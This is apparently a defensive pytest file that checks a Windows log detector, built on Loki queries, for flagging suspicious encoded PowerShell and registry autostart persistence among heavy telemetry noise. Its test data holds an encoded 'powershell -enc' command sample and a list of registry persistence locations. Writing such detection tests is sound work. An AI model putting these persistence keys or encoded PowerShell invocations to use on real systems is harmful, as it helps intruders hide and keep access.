def _registry_noise(n: int) -> list[str]:
    # Kai kurios Sysmon konfigūracijos registruoja visus registro rašymus (OTRF: ~48 tūkst. įvykių).
    return [_registry_set(f"HKLM\\System\\CurrentControlSet\\Services\\svc{i}\\ImagePath",
                          image="C:\\Windows\\system32\\services.exe") for i in range(n)]


def test_dense_registry_telemetry_does_not_crowd_out_other_rules():
    encoded = _scriptblock("powershell -enc SQBFAFgA")
    alerts = WindowsRuleDetector(FakeLoki(_registry_noise(6000) + [encoded])).check(now=T0)
    assert [a.alert_type for a in alerts] == ["win_suspicious_powershell"]


def test_run_key_change_is_found_among_dense_registry_telemetry():
    run_key = _registry_set(HKCU + CURRENT_VERSION + "\\Run\\Updater")
    alerts = WindowsRuleDetector(FakeLoki(_registry_noise(6000) + [run_key])).check(now=T0)
    assert [a.alert_type for a in alerts] == ["win_autostart_registry"]


@pytest.mark.parametrize("target", [
    "HKLM" + CURRENT_VERSION + "\\RunOnceEx\\0001\\Depend\\1",
    HKCU + CURRENT_VERSION + "\\Policies\\Explorer\\Run\\atomictest",
    HKCU + "\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\Load",
    "HKLM\\System\\CurrentControlSet\\Control\\Session Manager\\BootExecute",
    "hklm\\software\\wow6432node\\microsoft\\windows\\currentversion\\run\\lowercase",
])
def test_registry_query_filter_lets_every_documented_location_through(target):
    assert [a.alert_type for a in WindowsRuleDetector(FakeLoki([_registry_set(target)])).check(now=T0)] \
        == ["win_autostart_registry"]


def test_startup_folder_redirect_passes_the_registry_query_filter():
    target = HKCU + CURRENT_VERSION + "\\Explorer\\User Shell Folders\\Startup"
    line = _registry_set(target, details="C:\\Users\\Public\\x\\")
    assert [a.alert_type for a in WindowsRuleDetector(FakeLoki([line])).check(now=T0)] \
        == ["win_autostart_registry"]


def test_registry_line_filter_runs_after_the_event_id_stage():
    # Išmatuota su tikru Loki (OTRF, 121 penkių min. langas): tas pats filtras prieš event_id sąlygą
    # tikrina kiekvieną lango eilutę ir užklausa trunka vid. 1,07 s, po jos — 41 ms; eilutės tos pačios.
    loki = FakeLoki([])
    WindowsRuleDetector(loki).check(now=T0)
    filtered = [q for q in loki.queries if "|~" in q]
    assert len(filtered) == 1
    assert filtered[0].index("event_id=~") < filtered[0].index("|~")


@pytest.mark.parametrize("line_filter", ["(?<!x)Run", "Run(?=x)", "(Run)\\1", "Run(?!x)", "(?>Run)x", "Run++", "Run\\Z"])
def test_fake_loki_refuses_a_line_filter_that_real_loki_cannot_run(line_filter):
    # Loki naudoja RE2 sintaksę (be „lookaround“ ir atgalinių nuorodų): toks filtras tikroje sistemoje
    # reikštų užklausos klaidą ir tylų taisyklės neveikimą, o Python `re` jį priimtų.
    query = '{job="windows"} | json event_id="event_id" | event_id=~"13" |~ `%s`' % line_filter
    with pytest.raises(ValueError):
        FakeLoki([]).query_range(query)
